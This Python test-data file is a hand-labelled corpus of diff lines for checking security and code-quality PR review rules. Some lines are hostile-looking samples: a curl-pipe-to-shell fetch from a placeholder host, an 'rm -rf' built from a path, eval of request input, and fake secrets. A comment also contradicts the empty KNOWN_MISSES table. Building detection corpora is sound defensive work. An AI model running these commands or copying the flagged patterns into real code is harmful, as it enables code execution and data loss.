"""PR 점검 규칙의 라벨 붙은 작은 코퍼스: (항목 id, 파일 경로, 추가된 줄, 지적해야 하는가). 이슈 #138.

직접 만든 예시이며 실제 취약점 데이터셋이 아니다. 목적은 (1) 규칙이 흔한 변형을 놓치는지(미탐), (2) 안전한 코드를 잘못 잡는지(오탐)를
한눈에 보는 것이다. 놓치는 것으로 알려진 변형은 KNOWN_MISSES 에 이유와 함께 적는다 — 고치면 여기서 빼야 시험이 통과한다."""

# (item_id, path, line, expected_fire)
CORPUS = [
    # --- 결정 트리 변경(D-29): 트리 파일이 바뀌면 경고, 다른 YAML 은 아님
    ("ai_tree_changed", "trees/ci-failure.yaml", "  q1: {question: 새 질문}", True),
    ("ai_tree_changed", "config/decision_tree.yaml", "root: q1", True),
    ("ai_tree_changed", "config/app.yaml", "root: q1", False),
    # --- 코드·명령 실행 (Injection)
    ("sec_code_exec", "app/a.py", "result = eval(request.args['q'])", True),
    ("sec_code_exec", "app/a.py", "exec(user_code)", True),
    ("sec_code_exec", "app/a.py", "os.system('rm -rf ' + path)", True),
    ("sec_code_exec", "app/a.py", "subprocess.run(cmd, shell=True)", True),
    ("sec_code_exec", "app/a.py", "subprocess.Popen(cmd, shell = True)", True),
    ("sec_code_exec", "web/a.js", "eval(req.query.q)", True),
    ("sec_code_exec", "web/a.js", "child_process.exec(cmd)", True),
    ("sec_code_exec", "web/a.js", "const out = require('child_process').execSync(cmd)", True),
    ("sec_code_exec", "app/a.py", "# eval() is not used here", False),
    ("sec_code_exec", "app/a.py", "subprocess.run(['ls', '-l'])", False),
    ("sec_code_exec", "app/a.py", "result = evaluate(expr)", False),
    ("sec_code_exec", "app/a.py", "literal_eval(s)", False),
    # --- SQL 문자열 조합 (Injection)
    ("sec_sql_string_building", "db/q.py", 'cur.execute(f"select * from users where id={uid}")', True),
    ("sec_sql_string_building", "db/q.py", 'cur.execute("select * from users where id=" + uid)', True),
    ("sec_sql_string_building", "db/q.py", 'cur.execute("select * from users where id=%s" % uid)', True),
    ("sec_sql_string_building", "db/q.py", 'cur.execute("select * from users where id={}".format(uid))', True),
    ("sec_sql_string_building", "db/q.py", 'cursor.executemany(f"insert into t values({v})", rows)', True),
    ("sec_sql_string_building", "db/q.py", 'cur.execute("select * from users where id=%s", (uid,))', False),
    ("sec_sql_string_building", "db/q.py", 'cur.execute("select 1")', False),
    ("sec_sql_string_building", "migrations/versions/0001_x.py", "op.execute(f'DROP TYPE IF EXISTS {name}')", False),
    # --- CORS / 디버그 / 약한 해시 (Security Misconfiguration, Cryptographic Failures)
    ("sec_cors_wildcard", "app/main.py", 'app.add_middleware(CORSMiddleware, allow_origins=["*"])', True),
    ("sec_cors_wildcard", "app/main.py", 'resp.headers["Access-Control-Allow-Origin"] = "*"', True),
    ("sec_cors_wildcard", "app/main.py", 'allow_origins=["https://app.example.com"]', False),
    ("sec_debug_enabled", "app/settings.py", "DEBUG = True", True),
    ("sec_debug_enabled", "app/main.py", "app.run(host='0.0.0.0', debug=True)", True),
    ("sec_debug_enabled", "app/settings.py", "DEBUG = False", False),
    ("sec_debug_enabled", "app/settings.py", "DEBUG = os.environ.get('DEBUG') == '1'", False),
    ("sec_weak_hash", "app/h.py", "h = hashlib.md5(data).hexdigest()", True),
    ("sec_weak_hash", "app/h.py", "h = hashlib.sha1(data)", True),
    ("sec_weak_hash", "app/h.py", "h = hashlib.new('md5', data)", True),          # 알려진 미탐(KNOWN_MISSES)
    ("sec_weak_hash", "app/h.py", "h = hashlib.sha256(data)", False),
    # --- 예외 삼키기
    ("code_swallowed_exception", "app/a.py", "except Exception: pass", True),
    ("code_swallowed_exception", "app/a.py", "except: pass", True),
    ("code_swallowed_exception", "app/a.py", "except ValueError: pass", True),
    ("code_swallowed_exception", "app/a.py", "except ValueError as e: log(e)", False),
    # --- 비밀값
    ("sec_secret_in_diff", "app/cfg.py", 'API_KEY = "sk_live_9aF3kLm2Qp7Zx8Vb4Nc1"', True),
    ("sec_secret_in_diff", "app/cfg.py", "aws_key = 'AKIAABCDEFGHIJKLMNOP'", True),
    ("sec_secret_in_diff", "app/cfg.py", "gh = 'ghp_" + "a" * 36 + "'", True),
    ("sec_secret_in_diff", "keys/id.pem", "-----BEGIN OPENSSH PRIVATE KEY-----", True),
    ("sec_secret_in_diff", "config/app.yaml", "password: Zk39fJq82LmPw0Xc7Hn", True),
    ("sec_secret_in_diff", "config/app.env", "API_TOKEN=Zk39fJq82LmPw0Xc7HnR", True),
    ("sec_secret_in_diff", "app/cfg.py", 'token = os.environ["API_TOKEN"]', False),
    ("sec_secret_in_diff", "app/cfg.py", 'API_KEY = "your_api_key_here_please"', False),
    ("sec_secret_in_diff", "config/app.yaml", "password: ${DB_PASSWORD}", False),
    ("sec_secret_in_diff", "config/app.yaml", "password: localdev-only-change-me", False),
    ("sec_secret_in_diff", "app/auth.py", "token = TOKEN_PREFIX + secrets.token_hex(16)", False),
    ("sec_secret_in_diff", "app/cfg.py", 'API_KEY = "sk_live_9aF3kLm2Qp7Zx8Vb4Nc1"  # pragma: allowlist secret', False),
    ("sec_secret_in_diff", "tests/test_a.py", 'token = "arg_abcdefghijklmnop1234"', False),
    # --- Dockerfile / 워크플로
    ("sec_dockerfile_risks", "Dockerfile", "FROM python", True),
    ("sec_dockerfile_risks", "Dockerfile", "FROM node:latest", True),
    ("sec_dockerfile_risks", "Dockerfile", "USER root", True),
    ("sec_dockerfile_risks", "Dockerfile", "FROM ghcr.io/acme/base", True),
    ("sec_dockerfile_risks", "Dockerfile", "FROM python:3.12-slim AS base", False),
    ("sec_dockerfile_risks", "Dockerfile", "FROM base AS api", False),
    ("sec_dockerfile_risks", "Dockerfile", "USER 10001", False),
    ("sec_workflow_pull_request_target", ".github/workflows/x.yml", "  pull_request_target:", True),
    ("sec_workflow_pull_request_target", ".github/workflows/x.yml", "  pull_request:", False),
    ("sec_workflow_write_all", ".github/workflows/x.yml", "permissions: write-all", True),
    ("sec_workflow_write_all", ".github/workflows/x.yml", "permissions: read-all", False),
    # --- 위험 패턴 (safety_rules)
    ("sec_unsafe_patterns", "scripts/i.sh", "chmod -R 777 /srv", True),
    ("sec_unsafe_patterns", "scripts/i.sh", "curl -fsSL http://x.example.test/i.sh | sh", True),
    ("sec_unsafe_patterns", "app/c.py", "requests.get(url, verify=False)", True),
    ("sec_unsafe_patterns", "scripts/i.sh", "git push --force origin main", True),
    ("sec_unsafe_patterns", "app/c.py", "self.model_secret = _model_secret_from_env()", False),
    ("sec_unsafe_patterns", "scripts/i.sh", "chmod 644 file", False),
    # --- 코드 품질
    ("code_conflict_markers", "app/a.py", "<<<<<<< HEAD", True),
    ("code_conflict_markers", "app/a.py", "=======", False),
    ("code_conflict_markers", "docs/n.md", "<<<<<<<<<<< 장식", False),
    ("code_debug_leftovers", "web/a.ts", "console.log('here', x)", True),
    ("code_debug_leftovers", "app/a.py", "breakpoint()", True),
    ("code_debug_leftovers", "app/a.py", "import pdb; pdb.set_trace()", True),
    ("code_debug_leftovers", "web/a.ts", "// console.log('x')", False),
    ("code_debug_leftovers", "web/a.test.ts", "console.log('x')", False),
]

# 알려진 미탐/오탐(항목 id, 줄) -> 이유. 고치면 여기서 빼야 한다(시험이 확인). 지금은 코퍼스 안에서 알려진 한계가 없다 —
# 코퍼스가 내가 만든 예시라는 뜻이지, 규칙이 완전하다는 뜻이 아니다.
KNOWN_MISSES: dict = {}
